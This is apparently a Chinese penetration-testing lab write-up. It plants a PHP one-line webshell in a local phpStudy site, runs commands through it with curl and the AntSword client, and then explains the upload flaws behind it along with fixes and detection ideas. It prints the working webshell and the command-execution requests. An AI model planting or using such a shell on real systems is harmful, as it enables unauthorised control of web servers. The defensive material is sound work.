---
title: 一句话木马和蚁剑：拿到上传点之后怎么把权限稳住
date: 2026-11-26
updated: 2026-12-05
category: 渗透测试
tags: [一句话木马, 蚁剑, 文件上传, 后渗透]
excerpt: 上传点打通只是第一步，把 payload 换成一句话木马再用蚁剑接上去，才算真正拿到这个目录的读写和执行。这篇记一遍完整流程，也说清楚它为什么防不住。
---

实验目的：把文件上传点换成一句话木马，用蚁剑连上去，验证拿到的是目标目录的读写和执行权限。

系统环境：Windows 物理机 + phpStudy（PHP 7.3.4），站点根目录 D:\phpstudy_pro\WWW，用内置服务器起在 8080 端口

实验工具：curl、蚁剑（AntSword）

## 实施细节


1、先在站点根目录写一个 shell.php。

```php
<?php @eval($_POST["pass"]); ?>
```

2、拆开看这三部分。$_POST["pass"] 接收名为 pass 的参数，eval 把参数内容当 PHP 代码执行，@ 压掉报错。所以发什么代码，服务器就执行什么。它小到能塞进图片注释段、能塞进伪装过 Content-Type 的文件里，这就是它流行的原因。

3、在 Windows 物理机 PowerShell 里启动本地站点，先用 curl.exe 确认木马正常响应，再开客户端。

```powershell
php -S 0.0.0.0:8080 -t "D:\phpstudy_pro\WWW"
curl.exe -s -X POST --data "pass=echo 7*7;" http://127.0.0.1:8080/shell.php
```

输出：

```text
49
```

4、继续在 Windows 物理机查当前执行账号。

```powershell
curl.exe -s -X POST --data "pass=system('whoami');" http://127.0.0.1:8080/shell.php
```

输出：

```text
phantom\phantom
```

分析：这是 PHP 进程的运行账号。到这里命令执行已经确认，后面接客户端只是把操作做得更顺手。

5、打开蚁剑连上去。URL 填 `http://127.0.0.1:8080/shell.php`，密码填 pass，编码器用默认，双击连接。

![](../assets/img/lab/antsword-filemanager.png)

6、连接成功后的界面。左侧是目录树，右侧是文件列表，上方路径框能直接跳转。列表里能看到 shell.php 自己，说明连的就是这个站点目录。

7、右键菜单里能做的事：下载、上传、编辑、改权限、改时间戳，还有「在此处打开终端」。终端本质是把命令执行包成了 cmd 的样子，whoami、ipconfig 都能直接敲。

8、为什么这条路走得通。三个条件叠在一起：上传点只看 Content-Type 或只看扩展名，改个字段就绕过去；上传目录允许解析 PHP，文件落进去就是入口；文件名可控，想叫 shell.php 就叫 shell.php，连路径都不用猜。

9、防守方改哪里。按性价比排，先挡扩展名。

```php
$allow = ['jpg', 'png', 'gif'];
$ext = strtolower(pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION));
if (!in_array($ext, $allow, true)) { exit('bad type'); }
```

10、再让攻击者决定不了文件名。

```php
$name = bin2hex(random_bytes(8)) . '.' . $ext;
```

11、最后把上传目录的执行能力关掉。

```text
location ^~ /uploads/ { location ~ \.php$ { deny all; } }
```

12、再加一层兜底。disable_functions 关掉 system、exec、passthru 这类函数，open_basedir 限制目录。eval 不是函数关不掉，所以真正管用的是上传目录不可执行这一条，查关键字靠不住。

13、顺手记一条检测思路。一句话木马能变形，比如 $a($b)($_POST['x']) 这种拼接、call_user_func('assert', ...) 这种回调。所以规则要盯行为：POST 的值进了执行类函数、上传目录里出现 PHP 文件、同一个 IP 对同一个 PHP 文件高频 POST 且参数名固定。

## 实验小结

一句话木马本身没什么技术含量，一行 PHP 而已。它能成事，是因为它前面那些环节都没做：上传点没校验、目录能执行、文件名随便起。

所以修复的重点要放在上传接口校验和 Web 服务器目录权限配置上，单靠查杀特征码拦不住变形木马。
